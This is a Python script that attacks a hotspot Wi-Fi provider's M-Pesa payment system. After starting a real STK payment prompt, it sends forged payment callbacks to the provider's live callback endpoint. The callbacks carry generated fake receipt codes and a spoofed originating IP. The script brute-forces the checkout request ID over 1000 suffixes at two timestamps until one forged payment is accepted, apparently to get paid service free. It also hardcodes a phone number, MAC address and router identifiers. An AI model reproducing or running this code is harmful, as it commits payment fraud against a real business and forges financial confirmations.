import uuid
import pprint
import json
import time
from datetime import datetime, timedelta
from zoneinfo import ZoneInfo

import get_id
import txn_code
import lightspeed


EAT = ZoneInfo("Africa/Nairobi")

MAC_ADDRESS = "E4:A7:A0:D7:D6:06"
PHONE_NUMBER = "254101860601"
PHONE_SUFFIX = "101860601"
SITE = "EGERTON"
SITE_PACKAGE_ID = "feaed9b8-2748-4288-a022-9427ed1a3805"
AMOUNT = 500
ROUTER_ID = "f67301ac-3ecc-4071-bbeb-ba2a0b63ba5e"

CALLBACK_URL = "https://connect.lightspeed24x7.com/hotspot/mpesa/callback"
ORIGINATING_IP = "196.201.212.74"
BUSINESS_SHORTCODE = "5461636"

# Ordered offsets: test t-1 fully, then t-2 fully.
SECOND_OFFSETS = [-1, -2]

INTER_REQUEST_DELAY = 0.1


def now_eat():
    return datetime.now(EAT)


def log_timestamp(label, timestamp):
    timestamp = timestamp.astimezone(EAT)
    print(f"\n========== {label} ==========")
    print(f"Date:       {timestamp.strftime('%Y-%m-%d')}")
    print(f"Time:       {timestamp.strftime('%H:%M:%S.%f')}")
    print(f"Timezone:   {timestamp.strftime('%Z (UTC%z)')}")
    print(f"ISO 8601:   {timestamp.isoformat(timespec='microseconds')}")
    print("=" * (len(label) + 22))


def wait_until_next_minute_zero(max_wait=70):
    """Pin the wall clock to HH:MM:00.000 so STK second is unambiguous."""
    now = now_eat()
    seconds_into_minute = now.second + now.microsecond / 1_000_000
    wait = (60 - seconds_into_minute) % 60
    if wait < 1.0:
        wait += 60
    if wait > max_wait:
        print(f"Refusing to sleep {wait:.1f}s (max {max_wait}s). Aborting.")
        return False
    print(f"\nWaiting {wait:.2f}s for clock to reach HH:MM:00 ...")
    time.sleep(wait)
    log_timestamp("CLOCK PINNED", now_eat())
    return True


def build_checkout_request_id(component, target_dt):
    return get_id.generate_checkout_request_id(
        phone_suffix=PHONE_SUFFIX,
        unknown=component,
        date=target_dt.strftime("%d%m%Y"),
        time=target_dt.strftime("%H%M%S"),
    )


def try_callback(candidate_dt, component, transaction_datetime_for_callback):
    """Return (outcome, response, crid) where outcome in {'ignored','accepted','error'}."""
    checkout_request_id = build_checkout_request_id(component, candidate_dt)

    code = txn_code.generate_mpesa_code()
    print("CODE: ", code)
    response = lightspeed.send_mpesa_callback(
        url=CALLBACK_URL,
        originating_ip=ORIGINATING_IP,
        amount=AMOUNT,
        receipt_number=code,
        transaction_date=transaction_datetime_for_callback,
        phone_number=int(PHONE_NUMBER),
        checkout_request_id=checkout_request_id,
        merchant_request_id=str(uuid.uuid4()),
        business_shortcode=BUSINESS_SHORTCODE,
        timeout=15,
    )

    try:
        data = json.loads(response.get("response", "{}"))
    except json.JSONDecodeError:
        data = {}

    status = data.get("status")

    if status == "IGNORED":
        return "ignored", response, checkout_request_id
    if status is None:
        # parse failure / empty body -> do NOT treat as success
        return "error", response, checkout_request_id
    return "accepted", response, checkout_request_id


def stk_second_from(stk_accepted_at):
    """The second the STK prompt was accepted (truncated to whole second, EAT)."""
    return stk_accepted_at.astimezone(EAT).replace(microsecond=0)


def main():
    print("\nInitiating STK Push ...")

    stk_response = lightspeed.initiate_stk_push(
        mac_address=MAC_ADDRESS,
        phone_number=PHONE_NUMBER,
        site=SITE,
        site_package_id=SITE_PACKAGE_ID,
        amount=AMOUNT,
        router_id=ROUTER_ID,
    )
    stk_response_received_at = now_eat()

    print("\nSTK prompt response:")
    pprint.pprint(stk_response)

    if stk_response.get("status") != "STK_SENT":
        print("\nSTK Prompt returned an unexpected payload.")
        log_timestamp("STK RESPONSE RECEIVED", stk_response_received_at)
        return

    stk_accepted_at = stk_response_received_at
    log_timestamp("STK PROMPT ACCEPTED", stk_accepted_at)

    base_second = stk_second_from(stk_accepted_at)
    print(f"\nSTK second (truncated): {base_second.isoformat()}")

    transaction_datetime_for_callback = get_id.generate_date_time(date_for="callback")
    print(f"Transaction DateTime For Callback: {transaction_datetime_for_callback}")

    components = [f"{i:03d}" for i in range(1000)]

    # Strict ordered sweep: full 1000 at t-1, then full 1000 at t-2.
    for offset in SECOND_OFFSETS:
        candidate_dt = base_second + timedelta(seconds=offset)
        print(f"\n===== Pass: offset {offset:+d}s  ->  {candidate_dt.strftime('%d%m%Y %H%M%S')} =====")

        for component in components:
            outcome, response, crid = try_callback(
                candidate_dt, component, transaction_datetime_for_callback
            )

            if outcome == "ignored":
                time.sleep(INTER_REQUEST_DELAY)
                print("Response:")
                print(response)

                continue

            if outcome == "error":
                print(f'\nUnexpected response at component "{component}" (offset {offset:+d}). Aborting.')
                print(f"CheckoutRequestID: {crid}")
                pprint.pprint(response)
                return

            # outcome == "accepted"
            callback_accepted_at = now_eat()
            print(f'\nComponent "{component}" accepted ✅  (offset {offset:+d}s)')
            print(f"CheckoutRequestID: {crid}")
            log_timestamp("CALLBACK ACCEPTED", callback_accepted_at)

            elapsed = (callback_accepted_at - stk_accepted_at).total_seconds()
            print(f"\nElapsed STK→callback: {elapsed:.6f}s")
            print(f"Resolved offset from STK second: {offset:+d}s")
            print(f"Resolved component: {component}")

            print("\nCallback response:")
            pprint.pprint(response)
            return

        print(f"Offset {offset:+d}s exhausted with no acceptance.")

    print("\nNo (second, component) combination was accepted across tested offsets. ❌")


if __name__ == "__main__":
    if not wait_until_next_minute_zero():
        raise SystemExit(1)
    main()